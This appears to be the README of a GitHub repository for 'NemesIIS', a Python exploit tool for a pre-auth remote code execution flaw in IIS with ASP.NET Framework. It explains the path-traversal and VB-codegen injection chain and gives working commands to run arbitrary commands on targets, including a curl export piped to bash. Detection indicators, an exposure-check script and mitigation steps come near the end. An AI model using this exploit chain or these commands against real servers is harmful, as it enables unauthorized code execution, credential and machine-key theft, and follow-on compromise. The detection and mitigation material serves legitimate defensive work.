# NemesIIS CVE-2026-142748

![python](https://img.shields.io/badge/python-3.8%2B-3776AB?style=flat-square&logo=python&logoColor=white)
![deps](https://img.shields.io/badge/dependencies-none-success?style=flat-square)
![license](https://img.shields.io/badge/license-MIT-green?style=flat-square)
![cve](https://img.shields.io/badge/CVE-2026--142748-NemesIIS-critical?style=flat-square)
![cvss](https://img.shields.io/badge/CVSS%203.1-9.8-red?style=flat-square)
[![ci](https://github.com/4B3R4M4-607D/NemesIIS/actions/workflows/ci.yml/badge.svg)](https://github.com/4B3R4M4-607D/NemesIIS/actions/workflows/ci.yml)

Pre-auth remote code execution in **IIS + ASP.NET Framework** (CVE-2026-142748): one GET request, no credentials. The command runs inside `w3wp.exe` as the app pool identity and its output comes back in the response body.

```console
$ ./exploit.py --target http://192.168.138.129 --check
[*] [3/24] amd64_…_4.0.15806.0_none_a7c19c2403ed1c0f seg_dec=245 attempt=1
[*] HTTP/1.1 200 OK

[+] VULNERABLE - header X-NemesIIS: c0c3ad7a               (no command executed yet)

$ ./exploit.py --target http://192.168.138.129 --cmd "whoami /priv" --winsxs amd64_…
[+] VULNERABLE - command output (790 byte body)
[+] --- command output ---

PRIVILEGES INFORMATION
----------------------
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
```

![Windows Target](assets/windows.png)

![Linux Attacker](assets/linux.png)

*Real capture: Windows Server 2022 eval, build 10.0.20348.587, .NET 4.8.04161, stock IIS site, no application changes — details under [Verified](#verified).*

> **Authorized testing only.** This executes commands as `iis apppool\defaultapppool` on
> the target. Use it only where you have permission.

---

## Why this tool

- **Zero dependencies** — Python 3.8+ standard library. Copy one file and run.
- **Raw HTTP, deliberately.** `requests`/`urllib3` normalise `/..` and turn `\` into `%5C`; both kill the exploit chain. This writes the request straight to a socket.
- **Safe first mode.** `--check` proves exploitability with a random nonce header and never executes anything.
- **Chain-aware.** Enforces the 255-byte segment budget, emits the `#If P=0` /`#Const P=1` compile guard, works around the `.cctor` compile cache with unique padding, and reads `400` / `404` / `500` for what they actually mean.
- **Repeatable by hand.** `--dry-run` prints the exact bytes and `--print-curl` prints a paste-ready `curl` (with `--path-as-is`), so the request can be replayed without the tool.

## The vulnerability

Three logic bugs, no memory corruption:

1. **Cookieless filter confusion.** With `/(X(A))/` in the URL and a `?` right after a `..`, `aspnet_filter.dll` rewinds the output pointer but not `savedQuery`, so part of the query becomes path text. That smuggles `\..` into the path-info handler while `Request.Path` shrinks to `/` — bypassing `maxUrlLength` and the `:` filter.
2. **Legacy path handling.** `System.IO.Path.LegacyNormalizePath` collapses `...` / `....` into `..`, while HTTP.sys and IIS still see an ordinary file name. A physical path over 259 bytes drops `IsSuspiciousPhysicalPath()` into a hand-rolled fallback that only recognises `\..\`, so the traversal survives.
3. **Unguarded codegen.** `VBCodeGenerator` writes the page's file name into `#ExternalSource("…")` without escaping. Typographic quotes (`”`, U+201D) and U+2028 are legal in a Windows file name and valid in VB source, so our statements are compiled with the page. They run from `Shared Sub New` (`.cctor`), which is executed when the page type is instantiated — before ASP.NET raises "leading .. above top directory".

```
request -> http.sys -> aspnet_filter -> path check -> VB compiler -> .cctor
             URL limits   query→path        legacy "..."   unescaped
                          confusion         -> traversal     #ExternalSource
```

The file name appears once per code block, so the payload opens with `#If P=0` (undefined -> 0, so the block compiles and runs), sets `#Const P=1`, and every later occurrence is skipped — avoiding a duplicate `Shared Sub New`.

### Preconditions on the target

| Requirement | Why |
|---|---|
| IIS + ASP.NET Framework (not .NET 5+/Core, not ASP.NET Core) | the vulnerable codegen lives in `System.Web` |
| `httpRuntime targetFramework` unset or < 4.6.2 | keeps `UseLegacyPathHandling` on; the default for most sites |
| a VB-compiled `.aspx` with at least one `<% %>` code block | `#ExternalSource` is emitted per code block |
| carrier directory name known | it contains a content hash; enumerate with `dir C:\Windows\WinSxS\*aspnet_webadmin*` |

The tool ships 49 carrier names (x86/amd64/arm64, in-box and installer builds, plus a PowerShell Web Access page) and sweeps them automatically.

## Install

```bash
git clone https://github.com/4B3R4M4-607D/NemesIIS.git
cd NemesIIS
python3 exploit.py --help
```

No install step. Optional, for a `nemesiis` command on your PATH (still no dependencies):

```bash
pipx install .        # or: pip install --user .
nemesiis --version    # nemesiis 1.1
```

## Usage

```bash
# is this host exploitable? (nonce marker, no command execution)
python3 exploit.py --target http://10.10.10.5

# run a command; stdout comes back in the response body
python3 exploit.py --target http://10.10.10.5:8080 --cmd "whoami /priv"

# carrier already known: skip the sweep
python3 exploit.py --target http://T --cmd whoami \
  --winsxs amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f

# through an intercepting proxy / self-signed TLS
python3 exploit.py --target https://T --cmd "cmd /c dir C:\\Users" --proxy http://127.0.0.1:8080

# export instead of send
python3 exploit.py --target http://T --cmd whoami --dry-run
python3 exploit.py --target http://T --cmd whoami --print-curl | bash
```

### Options

| Flag | Purpose |
|---|---|
| `--target URL` | Base URL of one IIS site (`http://`, `https://`, `host:port`) |
| `--cmd "…"` | Command to execute, sent in the `X-Cmd` header (no 255-char or `/` limit) |
| `--inline-cmd` | Put the command in the URL instead (~43 chars, no `/` or quotes) |
| `--check` | Marker only, no execution (default when `--cmd` is absent) |
| `--winsxs NAME` | WinSxS carrier directory; repeatable, replaces the built-in list |
| `--webroot-page FILE` | Target a page inside the webroot instead (own app / lab) |
| `--page NAME` | Page file inside the carrier directory (`default.aspx`, `logon.aspx`) |
| `--arch {x86,amd64,arm64,all}` | Restrict the carrier list (follow the **app pool**, not the OS) |
| `--attempts N` | Retries per carrier on `500` (compile cache / `.cctor` reuse) |
| `--uniq-len N` | Length of the random virtual-path padding |
| `--delay S` | Throttle the sweep |
| `--proxy URL` | Absolute-URI proxy or `CONNECT` tunnel |
| `--timeout S` | Socket timeout |
| `--dry-run` / `--print-curl` | Show the exact request / a paste-ready curl command |

Exit codes: `0` confirmed, `1` not confirmed (network errors included), `2` usage error.

### Reading the result

| Response | Meaning |
|---|---|
| `200` + marker or non-empty body | vulnerable, code ran |
| `400`, 11-byte `Bad Request` | patched build (or the URL was rejected upstream) |
| `400` `Invalid URL` | http.sys refused the URL (segment too long) |
| `400` `maxUrlLength` | ASP.NET refused before compiling; the path is not reduced on that site |
| `404` on every carrier | legacy path handling off (`targetFramework` ≥ 4.6.2), or unknown carrier |
| `500` after a delay | page compiled but the payload did not run (`defaultLanguage="c#"`, `debug="true"`) |

If nothing confirms, the tool fingerprints the build from the detailed error page and tells you whether it sits before or after the 2026-12-08 update.

## Verified

Executed end to end against a live host — Windows Server 2022 eval, `10.0.20348.587`, .NET Framework `4.8.04161`, IIS 10.0, `DefaultAppPool` (64-bit), stock site, no application changes.

| Step | Result |
|---|---|
| `--check` sweep | carriers 1–2 `404` (not shipped on this build); carrier 3 `4.0.15806.0` → `200` + `X-NemesIIS: c0c3ad7a` |
| `--cmd "whoami /priv"` | `790`-byte body, `SeImpersonatePrivilege … Enabled` |
| `--cmd whoami` / `hostname` / `cmd /c ver` | `iis apppool\defaultapppool` / `WIN-38T5PE88N5J` / `10.0.20348.587` |
| plain `curl` from `--print-curl` | `200` + `X-NemesIIS: 65a6cad3`; `curl` exec returns `iis apppool\defaultapppool` |
| **negative control**: `<httpRuntime targetFramework="4.8" />` in the site root | `404` — and back to `200` after removing it |

What is **not** verified: behaviour on a patched build (expect a bare `400`), and the WSUS / RDWeb / Exchange / SharePoint carriers from the vendor research. Those rest on published work and are labelled as such.

## Detection

Request side — the URL is the giveaway:

- `/(X(` or `/(S(` **and** `%E2%80%9D` / `%E2%80%A8` in one request
- `..%20/`, `.../.../.../`, `?\\..` inside the path info
- `200` with `Content-Length: 0` from an unknown `.aspx` page

Host side — child processes of `w3wp.exe` running `cmd.exe`, `whoami`, `findstr machineKey`, `reg query …AutoGenKeys`, `powershell -enc`; temp files named `C:\Windows\Temp\o_??????.txt`.

One-line exposure check (elevated PowerShell, Windows Server):

```powershell
$v=[version](gp 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full').Version; $asp=(Get-WindowsFeature Web-Asp-Net45).InstallState; $c=@(gci C:\Windows\WinSxS -Directory -Filter '*aspnet_webadmin*' | ? { Test-Path (Join-Path $_.FullName 'default.aspx') }).Count; $fix=if($v.Build -ge 9000){[version]'4.8.9366.0'}elseif($v -ge [version]'4.8'){[version]'4.8.4813.0'}else{[version]'4.7.4152.0'}; if($v -lt $fix -and $asp -eq 'Installed' -and $c -gt 0){"LIKELY VULNERABLE - NET $v < fix $fix | ASP.NET $asp | carrier $c"}else{"NOT vulnerable - NET $v | ASP.NET $asp | carrier $c"}
```

```
LIKELY VULNERABLE - NET 4.8.4161 < fix 4.8.4813.0 | ASP.NET Installed | carrier 2
```

"LIKELY" is deliberate: the per-site `httpRuntime targetFramework` can still disable legacy path handling, so the decisive test is the nonce request.

## Mitigation

1. Install the 2026-12-08 .NET Framework update and restart. Fixed builds: 4.8.4813.0, 4.8.1 → 4.8.9366.0, 4.7.x → 4.7.4152.0, 3.5 → 2.0.50727.8990/9077/9192.
2. Raise `httpRuntime targetFramework` to **≥ 4.6.2** (turns legacy path handling off).
3. Interim: `Switch.System.IO.UseLegacyPathHandling=false` via `Aspnet.config`. It does not always take effect on sites that never declared a `targetFramework` — test it.
4. **Rotate `machineKey` after patching.** The update does not invalidate existing keys; stolen keys are a way back in (forged ViewState).
5. Do not raise `UrlSegmentMaxLength` — larger values only widen the blast radius.

## Lab

A stock Windows box is enough, no Docker required:

```powershell
Install-WindowsFeature Web-Server, Web-Asp-Net45, Web-Mgmt-Console -IncludeManagementTools
Get-ChildItem C:\Windows\WinSxS -Directory -Filter *aspnet_webadmin* | Select-Object -ExpandProperty Name
```

Do **not** run Windows Update first; it applies the fix. Then from your attack box:

```bash
python3 exploit.py --target http://<windows-ip> --check
python3 exploit.py --target http://<windows-ip> --cmd "whoami /priv"
```

Containers work too, but IIS needs a **Windows** container host:
`mcr.microsoft.com/dotnet/framework/aspnet:4.8-20261013-windowsservercore-ltsc2019`
predates the patch (its WinSxS carries both a `DCS`-compressed in-box page and a
plain-text installer copy). Docker on Linux refuses that image
(`operating system is not supported`).

## Scope

| Item | Value |
|---|---|
| CVE / name | CVE-2026-142748, NemesIIS |
| Class | Code injection into ASP.NET generated source (CWE-94; also CWE-116, CWE-22) |
| CVSS 3.1 | 9.8 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected | .NET Framework 3.5, 4.6.2–4.8.1 with IIS |
| Not affected | .NET 5+/Core, ASP.NET Core, apps that set `targetFramework` ≥ 4.6.2 |
| Fixed | 2026-12-08 (KB per OS/framework); CISA KEV 2026-12-09 |
| Research | Searchlight Cyber (Adam Kues) with OpenAI; RCA and PoC by VulnCheck |

Impact: confidentiality — `web.config`, machine keys, application data; integrity —
webshells, config tampering, pivot to WSUS/RDWeb/Exchange; availability — miners (XMRig)
and attempted ransomware (Mallox) seen in the wild.

## Credits

- Adam Kues / [Searchlight Cyber](https://www.slcyber.io/research/nemesiis-writeup) — the research
- [VulnCheck](https://www.vulncheck.com/blog/cve-2026-142748-nemesiis) — root cause analysis and PoC
- `dinosn/CVE-2026-142748`, `stevenyu113228/nemesiis-cve-2026-142748` — independent PoCs that validated the carrier list and the `WScript.Shell` output capture
- Microsoft MSRC — advisory and fixes

Re-implementation rather than a fork: no-execution `--check`, `--webroot-page` mode, shell-safe `--print-curl`, `.cctor`-aware carrier sweep.

## License

MIT — see [LICENSE](LICENSE).
